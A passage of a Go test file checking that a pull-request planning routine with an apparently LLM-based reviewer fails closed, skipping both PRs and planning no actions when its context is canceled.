	t.Run("fails closed when context is canceled", func(t *testing.T) {
		origLimit := maxConcurrentLLM
		maxConcurrentLLM = 1
		t.Cleanup(func() { maxConcurrentLLM = origLimit })

		runner := &mockRunner{
			prs: []PullRequest{makePR(701), makePR(702)},
		}
		reviewer := &mockReviewer{
			onReview: func(ctx context.Context, _ PullRequest, _ string) (bool, string, error) {
				return false, "", ctx.Err()
			},
		}

		ctx, cancel := context.WithCancel(context.Background())
		cancel()

		plan, err := planExecution(ctx, cfg, runner, reviewer, nil, workflowmeta.Metadata{})
		if err != nil {
			t.Fatalf("planExecution failed: %v", err)
		}
		if len(plan.Actions) != 0 {
			t.Fatalf("expected 0 planned actions on canceled context, got %+v", plan.Actions)
		}
		if len(plan.Results) != 2 || plan.Results[0].Action != ActionSkipped || plan.Results[1].Action != ActionSkipped {
			t.Fatalf("expected 2 skipped results on canceled context, got %+v", plan.Results)
		}
	})
}
